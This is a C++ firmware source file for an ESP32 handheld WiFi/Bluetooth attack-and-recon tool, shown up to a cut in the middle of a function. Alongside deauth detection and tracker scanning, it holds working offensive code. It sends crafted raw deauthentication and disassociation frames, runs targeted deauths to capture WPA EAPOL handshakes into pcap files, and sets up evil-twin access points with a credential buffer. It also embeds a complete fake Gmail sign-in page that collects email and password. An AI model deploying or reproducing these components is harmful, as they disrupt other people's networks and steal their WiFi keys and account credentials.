#include "recon_service.h"
#include "arp_mitm.h"
#include <LilyGoLib.h>
#include <WiFi.h>
#include "esp_wifi.h"
#include <NimBLEDevice.h>
#include <DNSServer.h>
#include <ESPAsyncWebServer.h>
#include <SD.h>
#include <FS.h>
#include <time.h>
#include <cctype>
#include "lwip/etharp.h"
#include "lwip/netif.h"
#include "lwip/ip4_addr.h"
#include "lwip/tcpip.h"
#include "../web/web_server.h"
#include "time_sync.h"
#include "haptic.h"
#include "wars_sync_service.h"
#include <HTTPClient.h>
#include <WiFiClientSecure.h>
#include <NimBLEDevice.h>
#include "ble_uart_service.h"
#include <ArduinoJson.h>

#define MAX_WIFI_RESULTS 30
#define MAX_BLE_RESULTS  30
#define DEAUTH_BURST_COUNT 10
#define DEAUTH_BURST_INTERVAL_MS 50
#define ARP_SEND_INTERVAL_MS 20
#define ARP_COLLECT_WAIT_MS  3000

#define PCAP_RING_COUNT  16
#define PCAP_RING_MAXPKT 1600
struct PcapRingEntry {
    uint32_t ts_sec;
    uint32_t ts_usec;
    uint16_t len;
    uint8_t  data[PCAP_RING_MAXPKT];
};
static PcapRingEntry*  pcap_ring = nullptr;
static volatile int    pcap_ring_head = 0;
static volatile int    pcap_ring_tail = 0;
static int             pcap_flush_counter = 0;

static ReconWiFi wifi_results[MAX_WIFI_RESULTS];
static int wifi_count = 0;

static BleDevice ble_results[MAX_BLE_RESULTS];
static int ble_count = 0;

static volatile bool flag_wifi_scan = false;
static volatile bool flag_ble_scan = false;
static volatile bool flag_deauth = false;
static volatile bool flag_deauth_all = false;
static volatile bool flag_sniffer = false;
static volatile bool flag_deauth_detect = false;
static volatile bool flag_stop = false;
static volatile bool flag_arp_scan = false;
static volatile bool flag_ip_sniff = false;
static volatile bool flag_adsb_track = false;

static double adsb_target_lat = 0.0;
static double adsb_target_lon = 0.0;
static char adsb_airport_name_str[32] = "";
static bool adsb_waiting_wifi = false;
static uint32_t adsb_wifi_start_ms = 0;
static AdsbAircraft adsb_aircraft_list[MAX_ADSB_AIRCRAFT];
static int adsb_aircraft_count = 0;
static bool adsb_has_aircraft = false;
static char adsb_status_str[64] = "Initializing...";
static uint32_t adsb_last_poll_ms = 0;
static char adsb_last_flight_route[32] = "";
static char adsb_last_flight_code[16] = "";

static volatile int ble_scan_duration = 10;

static int sniffer_channel = 0;
static int sniffer_packets = 0;
static int deauth_detected_count = 0;

static volatile bool deauth_shield_active = false;
static uint32_t deauth_shield_frames_sent = 0;
static uint32_t deauth_shield_channel_lock_ms = 0;
static uint8_t  deauth_shield_locked_channel = 0;

static void send_reauth_response(const uint8_t* bssid, const uint8_t* client);

struct DeauthEvent {
    uint8_t src[6];
    uint8_t dst[6];
    uint8_t bssid[6];
    uint8_t subtype;
    uint32_t time;
};

#define MAX_DEAUTH_EVENTS 5
static DeauthEvent deauth_log[MAX_DEAUTH_EVENTS];
static DeauthEventExt deauth_log_ext[MAX_DEAUTH_EVENTS];
static int deauth_log_count = 0;
static int deauth_log_index = 0;

struct OuiEntry { uint8_t oui[3]; const char* vendor; };
static const OuiEntry OUI_TABLE[] = {
    {{0x24, 0x6F, 0x28}, "ESPRESSIF"},
    {{0xD8, 0x3A, 0xDD}, "ESPRESSIF"},
    {{0x48, 0x3F, 0xDA}, "ESPRESSIF"},
    {{0xDC, 0xA6, 0x32}, "RASPBERRY PI"},
    {{0xB8, 0x27, 0xEB}, "RASPBERRY PI"},
    {{0xE4, 0x5F, 0x01}, "RASPBERRY PI"},
    {{0x00, 0xC0, 0xCA}, "ALFA NETWORK"},
    {{0x00, 0x13, 0x37}, "HAK5 GEAR"},
    {{0x00, 0x20, 0x91}, "PANDA WIFI"},
};
#define OUI_TABLE_SIZE (int)(sizeof(OUI_TABLE)/sizeof(OUI_TABLE[0]))

static const char* lookup_oui(const uint8_t* mac) {
    for (int i = 0; i < OUI_TABLE_SIZE; i++) {
        if (memcmp(mac, OUI_TABLE[i].oui, 3) == 0)
            return OUI_TABLE[i].vendor;
    }
    return "UNKNOWN";
}

static float estimate_distance(int8_t rssi) {
    if (rssi >= -42) return 1.0f;
    return powf(10.0f, (-42.0f - (float)rssi) / 25.0f);
}

struct BurstTracker { uint8_t src[6]; uint8_t count; uint32_t window_ms; };
#define MAX_BURST_TRACKERS 8
static BurstTracker burst_trackers[MAX_BURST_TRACKERS];
static int burst_tracker_count = 0;

static uint8_t IRAM_ATTR get_burst_count(const uint8_t* src, uint32_t now) {
    for (int i = 0; i < burst_tracker_count; i++) {
        if (memcmp(burst_trackers[i].src, src, 6) == 0) {
            if (now - burst_trackers[i].window_ms < 1000) {
                burst_trackers[i].count++;
                return burst_trackers[i].count;
            } else {
                burst_trackers[i].count = 1;
                burst_trackers[i].window_ms = now;
                return 1;
            }
        }
    }
    int slot = burst_tracker_count < MAX_BURST_TRACKERS ? burst_tracker_count++ : 0;
    memcpy(burst_trackers[slot].src, src, 6);
    burst_trackers[slot].count = 1;
    burst_trackers[slot].window_ms = now;
    return 1;
}

#define MAX_SUSPECT_WINDOW 12
struct SuspectFrame {
    uint8_t  mac[6];
    int8_t   rssi;
    uint8_t  frame_subtype;
    uint32_t ts;
};
static SuspectFrame suspect_window[MAX_SUSPECT_WINDOW];
static int suspect_window_idx = 0;

static void IRAM_ATTR suspect_window_push(const uint8_t* mac, int8_t rssi, uint8_t sub, uint32_t ts) {
    memcpy(suspect_window[suspect_window_idx].mac, mac, 6);
    suspect_window[suspect_window_idx].rssi = rssi;
    suspect_window[suspect_window_idx].frame_subtype = sub;
    suspect_window[suspect_window_idx].ts = ts;
    suspect_window_idx = (suspect_window_idx + 1) % MAX_SUSPECT_WINDOW;
}

static bool find_suspect(int8_t deauth_rssi, uint32_t now,
                          char* out_mac, char* out_type) {
    out_mac[0] = '\0'; out_type[0] = '\0';
    int best = -1;
    int best_diff = 15;
    for (int i = 0; i < MAX_SUSPECT_WINDOW; i++) {
        const SuspectFrame& sf = suspect_window[i];
        if (sf.ts == 0) continue;
        if (now - sf.ts > 800) continue;
        int diff = abs((int)sf.rssi - (int)deauth_rssi);
        if (diff < best_diff) {
            best_diff = diff;
            best = i;
        }
    }
    if (best < 0) return false;
    const SuspectFrame& sf = suspect_window[best];
    snprintf(out_mac, 18, "%02X:%02X:%02X:%02X:%02X:%02X",
             sf.mac[0],sf.mac[1],sf.mac[2],
             sf.mac[3],sf.mac[4],sf.mac[5]);
    switch (sf.frame_subtype) {
        case 0x04: strncpy(out_type, "PROBE_REQ",  15); break;
        case 0x05: strncpy(out_type, "PROBE_RESP", 15); break;
        case 0x08: strncpy(out_type, "BEACON",     15); break;
        case 0x0B: strncpy(out_type, "AUTH",       15); break;
        default:   strncpy(out_type, "MGMT",       15); break;
    }
    return true;
}

static volatile uint32_t channel_packets[14] = {0};

uint32_t recon_get_channel_packets(int ch) {
    if (ch < 1 || ch > 13) return 0;
    return channel_packets[ch];
}
void recon_reset_channel_packets(void) {
    memset((void*)channel_packets, 0, sizeof(channel_packets));
}

static char attacker_log_path[72] = "";

static void attacker_log_open_session(void) {
    if (attacker_log_path[0] != '\0') return;
    if (SD.cardType() == CARD_NONE) return;
    if (!SD.exists("/attackerlog")) SD.mkdir("/attackerlog");
    time_t now = time(nullptr);
    struct tm t; localtime_r(&now, &t);
    snprintf(attacker_log_path, sizeof(attacker_log_path),
             "/attackerlog/session_%04d%02d%02d_%02d%02d%02d.csv",
             t.tm_year+1900, t.tm_mon+1, t.tm_mday,
             t.tm_hour, t.tm_min, t.tm_sec);
    File f = SD.open(attacker_log_path, FILE_WRITE);
    if (f) {
        f.println("timestamp,src_mac,dst_mac,bssid_mac,channel,rssi_dbm,"
                  "est_distance_m,vendor_oui,burst_count,is_broadcast,"
                  "attack_type,suspected_attacker_mac,suspect_frame_type");
        f.close();
    }
}

static void attacker_log_write_event(const DeauthEventExt* ev) {
    if (SD.cardType() == CARD_NONE) return;
    attacker_log_open_session();
    if (attacker_log_path[0] == '\0') return;
    File f = SD.open(attacker_log_path, FILE_APPEND);
    if (!f) return;
    char ts[24];
    time_t now = time(nullptr);
    struct tm t; localtime_r(&now, &t);
    snprintf(ts, sizeof(ts), "%04d-%02d-%02d %02d:%02d:%02d",
             t.tm_year+1900, t.tm_mon+1, t.tm_mday,
             t.tm_hour, t.tm_min, t.tm_sec);
    bool is_bc = (ev->dst[0]==0xFF && ev->dst[1]==0xFF && ev->dst[2]==0xFF);
    const char* atype;
    if (ev->burst_count >= 5 && is_bc)      atype = "BURST_BROADCAST";
    else if (ev->burst_count >= 5)          atype = "BURST_TARGETED";
    else                                    atype = "SINGLE";
    f.printf("%s,%02X:%02X:%02X:%02X:%02X:%02X,%02X:%02X:%02X:%02X:%02X:%02X,"
             "%02X:%02X:%02X:%02X:%02X:%02X,%d,%d,%.1f,%s,%d,%s,%s,%s,%s\n",
        ts,
        ev->src[0],ev->src[1],ev->src[2],ev->src[3],ev->src[4],ev->src[5],
        ev->dst[0],ev->dst[1],ev->dst[2],ev->dst[3],ev->dst[4],ev->dst[5],
        ev->bssid[0],ev->bssid[1],ev->bssid[2],
        ev->bssid[3],ev->bssid[4],ev->bssid[5],
        ev->channel, ev->rssi, ev->est_distance_m,
        ev->vendor, ev->burst_count,
        is_bc ? "true" : "false", atype,
        ev->suspect_mac[0] ? ev->suspect_mac : "N/A",
        ev->suspect_type[0] ? ev->suspect_type : "N/A");
    f.close();
}

bool recon_get_deauth_event_ext(int idx, DeauthEventExt* out) {
    if (!out || idx < 0 || idx >= deauth_log_count) return false;
    int actual_idx = (deauth_log_index - deauth_log_count + idx + MAX_DEAUTH_EVENTS) % MAX_DEAUTH_EVENTS;
    *out = deauth_log_ext[actual_idx];
    return true;
}

void recon_clear_deauth_events(void) {
    deauth_log_count = 0;
    deauth_log_index = 0;
    burst_tracker_count = 0;
    memset(suspect_window, 0, sizeof(suspect_window));
    suspect_window_idx = 0;
    attacker_log_path[0] = '\0';
    recon_reset_channel_packets();
}

int recon_get_deauth_event_count(void) {
    return deauth_log_count;
}

bool recon_get_deauth_event(int idx, uint8_t* src, uint8_t* dst, uint8_t* bssid, uint8_t* subtype, uint32_t* time) {
    if (idx < 0 || idx >= deauth_log_count) return false;
    int actual_idx = (deauth_log_index - deauth_log_count + idx + MAX_DEAUTH_EVENTS) % MAX_DEAUTH_EVENTS;
    memcpy(src, deauth_log[actual_idx].src, 6);
    memcpy(dst, deauth_log[actual_idx].dst, 6);
    memcpy(bssid, deauth_log[actual_idx].bssid, 6);
    *subtype = deauth_log[actual_idx].subtype;
    *time = deauth_log[actual_idx].time;
    return true;
}
static bool sniffer_hopping = false;
static uint32_t sniffer_hop_time = 0;
static bool was_web_server_active = false;

static char beacon_ssids[BEACON_SSID_COUNT][BEACON_SSID_LEN];
static int beacon_ssid_count = 0;
static uint32_t beacon_last_send_ms = 0;
static volatile bool flag_beacon_spam = false;

static char et_ssid[33] = "";
static int et_channel = 6;
static char et_target_bssid[18] = "";
static char et_html_file_path[128] = "";
static char et_last_credential[256] = "";
static volatile bool et_new_cred = false;
static volatile bool flag_evil_twin = false;
static uint32_t et_deauth_last_ms = 0;

static DNSServer* dnsServer = nullptr;
static AsyncWebServer* etServer = nullptr;

static volatile bool bitgotchi_active = false;
static volatile bool flag_bitgotchi_start = false;
static volatile bool flag_bitgotchi_stop = false;
static BitgotchiMode bitgotchi_mode = BITGOTCHI_OFF;
static int bitgotchi_friends = 0;
static int bitgotchi_handshakes = 0;
static char bitgotchi_last_event[128] = "Initializing...";
static volatile bool bitgotchi_new_event = false;
static uint32_t bitgotchi_hop_ms = 0;
static uint32_t bitgotchi_beacon_ms = 0;
static uint8_t bitgotchi_ch_idx = 0;
static const uint8_t bitgotchi_channels[] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13};

#define BITGOTCHI_MAX_APS 50
static char bitgotchi_aps[BITGOTCHI_MAX_APS][33];
static int bitgotchi_ap_count = 0;
static uint8_t PWNGRID_MAC[6] = {0xDE, 0xAD, 0xBE, 0xEF, 0xDE, 0xAD};

#define BITGOTCHI_HYBRID_COOLDOWN_MS  60000
#define BITGOTCHI_MAX_TARGETS         20
struct BitgotchiTarget {
    uint8_t bssid[6];
    uint8_t client[6];
    uint32_t last_deauth_ms;
    bool handshake_captured;
};
static BitgotchiTarget bitgotchi_targets[BITGOTCHI_MAX_TARGETS];
static int bitgotchi_target_count = 0;
static volatile bool bitgotchi_new_assoc_pending = false;
static uint8_t pending_assoc_bssid[6];
static uint8_t pending_assoc_client[6];

#define EAPOL_BUF_SIZE 512
static uint8_t eapol_frame_buf[EAPOL_BUF_SIZE];
static uint16_t eapol_frame_len = 0;
static volatile bool eapol_pending = false;
static volatile bool deauth_log_pending = false;
static volatile bool bitgotchi_new_ap_pending = false;
static char bitgotchi_pending_ssid[33] = "";

static const uint8_t PWNGRID_BEACON_HDR[] = {
    0x80, 0x00, 0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0xDE, 0xAD, 0xBE, 0xEF, 0xDE, 0xAD,
    0xDE, 0xAD, 0xBE, 0xEF, 0xDE, 0xAD,
    0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x64, 0x00,
    0x11, 0x04
};

static void bitgotchi_write_pcap(const char* bssid_str, const uint8_t* frame, uint16_t len) {
    if (SD.cardType() == CARD_NONE) return;
    if (!SD.exists("/bit")) SD.mkdir("/bit");

    char path[80];
    char safe_bssid[18];
    strncpy(safe_bssid, bssid_str, sizeof(safe_bssid));
    for (int i = 0; i < (int)strlen(safe_bssid); i++) {
        if (safe_bssid[i] == ':') safe_bssid[i] = '-';
    }
    snprintf(path, sizeof(path), "/bit/%s.pcap", safe_bssid);

    bool is_new = !SD.exists(path);
    File f = SD.open(path, FILE_APPEND);
    if (!f) return;

    if (is_new) {
        uint8_t hdr[24];
        uint32_t magic = 0xa1b2c3d4;
        uint16_t vmaj = 2, vmin = 4;
        int32_t  tz = 0;
        uint32_t sigfigs = 0, snaplen = 65535, network = 105;
        memcpy(hdr +  0, &magic,   4);
        memcpy(hdr +  4, &vmaj,    2);
        memcpy(hdr +  6, &vmin,    2);
        memcpy(hdr +  8, &tz,      4);
        memcpy(hdr + 12, &sigfigs, 4);
        memcpy(hdr + 16, &snaplen, 4);
        memcpy(hdr + 20, &network, 4);
        f.write(hdr, 24);
    }

    uint32_t ts_sec = (uint32_t)time(nullptr);
    uint32_t ts_usec = 0;
    uint32_t incl_len = len;
    uint32_t orig_len = len;
    uint8_t pkt_hdr[16];
    memcpy(pkt_hdr +  0, &ts_sec,   4);
    memcpy(pkt_hdr +  4, &ts_usec,  4);
    memcpy(pkt_hdr +  8, &incl_len, 4);
    memcpy(pkt_hdr + 12, &orig_len, 4);
    f.write(pkt_hdr, 16);
    f.write(frame, len);
    f.close();
}

static bool IRAM_ATTR bitgotchi_is_eapol(const uint8_t* frame, uint16_t len) {
    if (len < 36) return false;
    uint8_t type    = (frame[0] & 0x0C) >> 2;
    uint8_t subtype = (frame[0] & 0xF0) >> 4;
    if (type != 2) return false;
    if (subtype == 0  && len > 32 && frame[30] == 0x88 && frame[31] == 0x8E) return true;
    if (subtype == 8  && len > 34 && frame[32] == 0x88 && frame[33] == 0x8E) return true;
    return false;
}

static void IRAM_ATTR bitgotchi_parse_ssid(const uint8_t* frame, uint16_t len, char* ssid_out, int max_len) {
    ssid_out[0] = '\0';
    if (len < 38) return;
    int idx = 36;
    while (idx + 2 <= len) {
        uint8_t tag_num = frame[idx];
        uint8_t tag_len = frame[idx + 1];
        if (idx + 2 + tag_len > len) break;
        if (tag_num == 0) {
            int c_len = (tag_len >= max_len) ? (max_len - 1) : tag_len;
            memcpy(ssid_out, frame + idx + 2, c_len);
            ssid_out[c_len] = '\0';
            return;
        }
        idx += 2 + tag_len;
    }
}

static void bitgotchi_send_pwngrid_beacon(void) {
    const char* payload = "{\"name\":\"Bitgotchi\",\"face\":\"(^_^)\",\"version\":\"1.0.0\",\"grid_version\":\"1.10.3\",\"epoch\":1,\"identity\":\"bitgotchi_scr_terminal\",\"pwnd_run\":0,\"pwnd_tot\":0}";
    uint16_t plen = strlen(payload);
    uint8_t tag_len = (plen > 255) ? 255 : plen;

    size_t frame_len = sizeof(PWNGRID_BEACON_HDR) + 2 + plen;
    uint8_t* frame = (uint8_t*)malloc(frame_len);
    if (!frame) return;

    memcpy(frame, PWNGRID_BEACON_HDR, sizeof(PWNGRID_BEACON_HDR));
    int idx = sizeof(PWNGRID_BEACON_HDR);
    frame[idx++] = 0xDE;
    frame[idx++] = tag_len;
    memcpy(frame + idx, payload, tag_len);

    esp_wifi_80211_tx(WIFI_IF_AP, frame, frame_len, false);
    free(frame);
}

static void bitgotchi_send_targeted_deauth(const uint8_t* bssid, const uint8_t* client) {
    uint8_t deauth[26] = {
        0xC0, 0x00,
        0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00,
        0x07, 0x00
    };
    memcpy(deauth + 4,  client, 6);
    memcpy(deauth + 10, bssid,  6);
    memcpy(deauth + 16, bssid,  6);
    esp_wifi_80211_tx(WIFI_IF_AP, deauth, 26, false);
    vTaskDelay(1 / portTICK_PERIOD_MS);
    memcpy(deauth + 4,  bssid,  6);
    memcpy(deauth + 10, client, 6);
    memcpy(deauth + 16, bssid,  6);
    esp_wifi_80211_tx(WIFI_IF_AP, deauth, 26, false);
}

static int blackout_current_ch = 1;
static uint32_t blackout_ch_time = 0;

static char deauth_bssid[18] = {0};
static int  deauth_channel = 1;

static void start_adsb_track(void);
static void poll_adsb_track(void);

enum ReconState {
    RECON_IDLE,
    RECON_WIFI_SCANNING,
    RECON_BLE_SCANNING,
    RECON_DEAUTH_ACTIVE,
    RECON_DEAUTH_SENDING,
    RECON_DEAUTH_RESTORE,
    RECON_DEAUTH_ALL,
    RECON_SNIFFING,
    RECON_DEAUTH_DETECTING,
    RECON_EVIL_TWIN,
    RECON_BEACON_SPAMMING,
    RECON_ARP_SCANNING,
    RECON_IP_SNIFFING,
    RECON_ADSB_TRACKING
};
static ReconState state = RECON_IDLE;

static uint32_t deauth_last_burst_ms = 0;
static int deauth_frames_sent = 0;

static NimBLEScan* pBLEScan = nullptr;
static bool ble_scan_started = false;
static uint32_t ble_scan_start_ms = 0;
static int ble_scan_target_duration = 10;

static bool wifi_scan_requested = false;

static ArpDevice arp_results[MAX_ARP_RESULTS];
static int arp_count = 0;
static int arp_scan_idx = 0;
static uint32_t arp_last_send_ms = 0;
static uint32_t arp_collect_start_ms = 0;
static bool arp_collecting = false;
static uint32_t arp_base = 0;
static bool arp_waiting_wifi = false;
static uint32_t arp_wifi_start_ms = 0;
#define ARP_WIFI_TIMEOUT_MS 15000

static char sniff_target_ip[16] = "";
static char sniff_unique_ips[MAX_SNIFF_IPS][16];
static int  sniff_unique_ip_count = 0;
static File sniff_pcap_file;

static uint8_t deauth_frame[26] = {
    0xC0, 0x00,
    0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00,
    0x07, 0x00
};

static uint8_t disassoc_frame[26] = {
    0xA0, 0x00,
    0x00, 0x00,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00,
    0x07, 0x00
};

static const uint8_t deauth_reason_codes[] = {0x01, 0x04, 0x06, 0x07, 0x08};
static uint8_t deauth_reason_idx = 0;
static uint32_t deauth_burst_count = 0;

static const char GOOGLE_LOGO_B64[] =
    "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHdpZHRoPSI3MiIgaGVpZ2h0PSIyNCI+PHRleHQgeT0iMjAiIGZvbnQtc2l6ZT0iMjIiIGZvbnQtZmFtaWx5PSdBcmlhbCxzYW5zLXNlcmlmJyBmb250LXdlaWdodD0nYm9sZCc+PHTqc3BhbiBmaWxsPScjNDI4NUY0Jz5HPC90c3Bhbj48dHNwYW4gZmlsbD0nI0VBNDMzNSc+bzwvdHNwYW4+PHRzcGFuIGZpbGw9JyNGQkJDMDQnPm88L3RzcGFuPjx0c3BhbiBmaWxsPScjNDI4NUY0Jz5nPC90c3Bhbj48dHNwYW4gZmlsbD0nIzM0QTg1Myc+bDwvdHNwYW4+PHRzcGFuIGZpbGw9JyNFQTQzMzUnPmU8L3RzcGFuPjwvdGV4dD48L3N2Zz4=";

const char* DEFAULT_GOOGLE_HTML =
"<!DOCTYPE html><html><head><meta name='viewport' content='width=device-width, initial-scale=1'>"
"<style>body{font-family:Arial,sans-serif;background-color:#fff;margin:0;padding:20px;display:flex;justify-content:center;align-items:center;height:100vh;box-sizing:border-box;}"
".container{width:100%;max-width:360px;border:1px solid #dadce0;border-radius:8px;padding:40px 24px;text-align:center;}"
"h2{font-weight:400;margin-bottom:8px;color:#202124;}"
"p{color:#5f6368;font-size:16px;margin-bottom:30px;}"
"input[type=text],input[type=password]{width:100%;padding:14px;margin:8px 0;box-sizing:border-box;border:1px solid #dadce0;border-radius:4px;font-size:16px;}"
"input:focus{border-color:#1a73e8;outline:none;}"
"button{background-color:#1a73e8;color:white;border:none;padding:12px 24px;border-radius:4px;font-size:14px;font-weight:500;cursor:pointer;width:100%;margin-top:20px;}"
"button:hover{background-color:#1557b0;}</style></head><body>"
"<div class='container'>"
"<svg xmlns='http://www.w3.org/2000/svg' width='92' height='30' style='margin-bottom:24px;display:block;margin-left:auto;margin-right:auto;'>"
"<text y='26' font-size='26' font-family='Arial,sans-serif' font-weight='bold'>"
"<tspan fill='#4285F4'>G</tspan><tspan fill='#EA4335'>o</tspan><tspan fill='#FBBC04'>o</tspan>"
"<tspan fill='#4285F4'>g</tspan><tspan fill='#34A853'>l</tspan><tspan fill='#EA4335'>e</tspan>"
"</text></svg>"
"<h2>Sign in</h2><p>to continue to Gmail</p>"
"<form action='/login' method='POST'>"
"<input type='text' name='email' placeholder='Email or phone' required>"
"<input type='password' name='password' placeholder='Enter your password' required>"
"<button type='submit'>Next</button></form></div></body></html>";

static void parse_bssid(const char* str, uint8_t* out) {
    unsigned int b[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x", &b[0], &b[1], &b[2], &b[3], &b[4], &b[5]) == 6) {
        for (int i = 0; i < 6; i++) out[i] = (uint8_t)b[i];
    }
}

static const char* auth_type_str(wifi_auth_mode_t auth) {
    switch (auth) {
        case WIFI_AUTH_OPEN:            return "OPEN";
        case WIFI_AUTH_WEP:             return "WEP";
        case WIFI_AUTH_WPA_PSK:         return "WPA";
        case WIFI_AUTH_WPA2_PSK:        return "WPA2";
        case WIFI_AUTH_WPA_WPA2_PSK:    return "WPA/2";
        case WIFI_AUTH_WPA3_PSK:        return "WPA3";
        case WIFI_AUTH_WPA2_WPA3_PSK:   return "WPA2/3";
        case WIFI_AUTH_WAPI_PSK:        return "WAPI";
        default:                        return "OTHER";
    }
}

static bool payload_has_pattern(const NimBLEAdvertisedDevice* dev, const uint8_t* pattern, size_t pat_len) {
    if (!dev || !pattern || pat_len == 0) return false;
    const auto& payload = dev->getPayload();
    size_t payload_len = payload.size();
    if (payload_len < pat_len) return false;
    const uint8_t* pdata = payload.data();
    for (size_t i = 0; i <= payload_len - pat_len; i++) {
        if (memcmp(pdata + i, pattern, pat_len) == 0) return true;
    }
    return false;
}

static bool check_is_airtag(const NimBLEAdvertisedDevice* dev) {
    if (dev->haveName()) {
        std::string nm = dev->getName();
        std::string lower = nm;
        for (auto &c : lower) c = tolower(c);
        if (lower.find("mesh") != std::string::npos ||
            lower.find("flipper") != std::string::npos ||
            lower.find("gopro") != std::string::npos ||
            lower.find("insta") != std::string::npos ||
            lower.find("dji") != std::string::npos) {
            return false;
        }
        if (lower.find("airtag") != std::string::npos || lower.find("air tag") != std::string::npos || lower.find("findmy") != std::string::npos) {
            return true;
        }
    }
    if (dev->haveManufacturerData()) {
        auto mfg = dev->getManufacturerData();
        if (mfg.size() >= 27) {
            if ((uint8_t)mfg[0] == 0x4C && (uint8_t)mfg[1] == 0x00 && (uint8_t)mfg[2] == 0x12) {
                return true;
            }
        }
    }
    return false;
}

static bool check_is_smarttag(const NimBLEAdvertisedDevice* dev) {
    if (dev->haveName()) {
        std::string nm = dev->getName();
        std::string lower = nm;
        for (auto &c : lower) c = tolower(c);
        if (lower.find("smarttag") != std::string::npos ||
            lower.find("smart tag") != std::string::npos ||
            lower.find("galaxy tag") != std::string::npos ||
            lower.find("samsung tag") != std::string::npos) {
            return true;
        }
    }
    if (dev->haveServiceUUID()) {
        size_t count = dev->getServiceUUIDCount();
        for (size_t i = 0; i < count; i++) {
            std::string uStr = dev->getServiceUUID(i).toString();
            for (auto &c : uStr) c = tolower(c);
            if (uStr.find("fd5a") != std::string::npos || uStr.find("fd6f") != std::string::npos) {
                return true;
            }
        }
    }
    if (dev->haveManufacturerData()) {
        auto mfg = dev->getManufacturerData();
        if (mfg.size() >= 2) {
            if ((uint8_t)mfg[0] == 0x75 && (uint8_t)mfg[1] == 0x00) {
                return true;
            }
        }
    }
    return false;
}

static bool check_is_flipper(const NimBLEAdvertisedDevice* dev) {
    if (dev->haveName()) {
        std::string name = dev->getName();
        std::string name_lower = name;
        for (auto &c : name_lower) c = tolower(c);
        if (name_lower.find("flipper") != std::string::npos ||
            name_lower.find("fzp_") != std::string::npos ||
            name_lower.find("flip_") != std::string::npos ||
            name_lower.find("fz_") != std::string::npos ||
            name_lower.find("flip") != std::string::npos) {
            return true;
        }
    }

    if (dev->haveServiceUUID()) {
        size_t count = dev->getServiceUUIDCount();
        for (size_t i = 0; i < count; i++) {
            std::string uStr = dev->getServiceUUID(i).toString();
            for (auto &c : uStr) c = tolower(c);
            if (uStr.find("30820001") != std::string::npos || uStr.find("3082") != std::string::npos) {
                return true;
            }
        }
    }

    static const uint8_t flip_uuid16_1[] = {0x82, 0x30};
    static const uint8_t flip_uuid16_2[] = {0x30, 0x82};
    if (payload_has_pattern(dev, flip_uuid16_1, 2) || payload_has_pattern(dev, flip_uuid16_2, 2)) {
        return true;
    }
    return false;
}

static bool is_meshtastic_mac_name_match(const char* mac, const char* name) {
    if (!mac || !name) return false;
    int name_len = strlen(name);
    if (name_len < 5) return false;
    const char* underscore = strrchr(name, '_');
    if (!underscore) return false;
    if (strlen(underscore + 1) != 4) return false;
    const char* hex4 = underscore + 1;
    for (int i = 0; i < 4; i++) {
        if (!isxdigit((unsigned char)hex4[i])) return false;
    }
    int mac_len = strlen(mac);
    if (mac_len < 17) return false;
    char mac_hex4[5];
    mac_hex4[0] = mac[12];
    mac_hex4[1] = mac[13];
    mac_hex4[2] = mac[15];
    mac_hex4[3] = mac[16];
    mac_hex4[4] = '\0';
    return strcasecmp(hex4, mac_hex4) == 0;
}

static bool check_is_meshtastic(const NimBLEAdvertisedDevice* dev, const char* mac = nullptr, const char* name = nullptr) {
    std::string nm_str = "";
    if (name && strlen(name) > 0) nm_str = name;
    else if (dev->haveName()) nm_str = dev->getName();

    if (!nm_str.empty()) {
        std::string lower = nm_str;
        for (auto &c : lower) c = tolower(c);
        if (lower.find("meshtastic") != std::string::npos ||
            lower.find("meshtstc") != std::string::npos ||
            lower.find("mesh_") != std::string::npos ||
            lower.find("mesh-") != std::string::npos ||
            lower.find("mesh") != std::string::npos ||
            lower.find("t-beam") != std::string::npos ||
            lower.find("heltec") != std::string::npos ||
            lower.find("wisblock") != std::string::npos ||
            lower.find("rak4631") != std::string::npos ||
            lower.find("t-deck") != std::string::npos ||
            lower.find("t-echo") != std::string::npos) {
            return true;
        }
    }

    const char* mac_str = mac;
    std::string dev_mac_str = "";
    if (!mac_str) {
        dev_mac_str = dev->getAddress().toString();
        mac_str = dev_mac_str.c_str();
    }
    if (is_meshtastic_mac_name_match(mac_str, nm_str.c_str())) {
        return true;
    }

    if (dev->haveServiceUUID()) {
        size_t count = dev->getServiceUUIDCount();
        for (size_t i = 0; i < count; i++) {
            std::string uStr = dev->getServiceUUID(i).toString();
            for (auto &c : uStr) c = tolower(c);
            if (uStr.find("cb0b6117") != std::string::npos || uStr.find("6117") != std::string::npos) {
                return true;
            }
        }
    }

    static const uint8_t mesh_uuid16_1[] = {0x17, 0x61};
    static const uint8_t mesh_uuid16_2[] = {0x61, 0x17};
    if (payload_has_pattern(dev, mesh_uuid16_1, 2) || payload_has_pattern(dev, mesh_uuid16_2, 2)) {
        return true;
    }
    return false;
}

static bool check_is_meshcore(const NimBLEAdvertisedDevice* dev) {
    if (dev->haveName()) {
        std::string nm = dev->getName();
        std::string lower = nm;
        for (auto &c : lower) c = tolower(c);
        if (lower.find("meshcore") != std::string::npos ||
            lower.find("mesh_core") != std::string::npos ||
            lower.find("mesh-core") != std::string::npos ||
            lower.find("mc_node") != std::string::npos) {
            return true;
        }
    }
    if (dev->haveServiceUUID()) {
        size_t count = dev->getServiceUUIDCount();
        for (size_t i = 0; i < count; i++) {
            std::string uStr = dev->getServiceUUID(i).toString();
            for (auto &c : uStr) c = tolower(c);
            if (uStr.find("4d455348") != std::string::npos) {
                return true;
            }
        }
    }
    static const uint8_t mc_pattern[] = {'M', 'E', 'S', 'H'};
    if (payload_has_pattern(dev, mc_pattern, 4)) {
        return true;
    }
    return false;
}

static bool check_is_camera(const NimBLEAdvertisedDevice* dev, char* out_type, size_t max_len) {
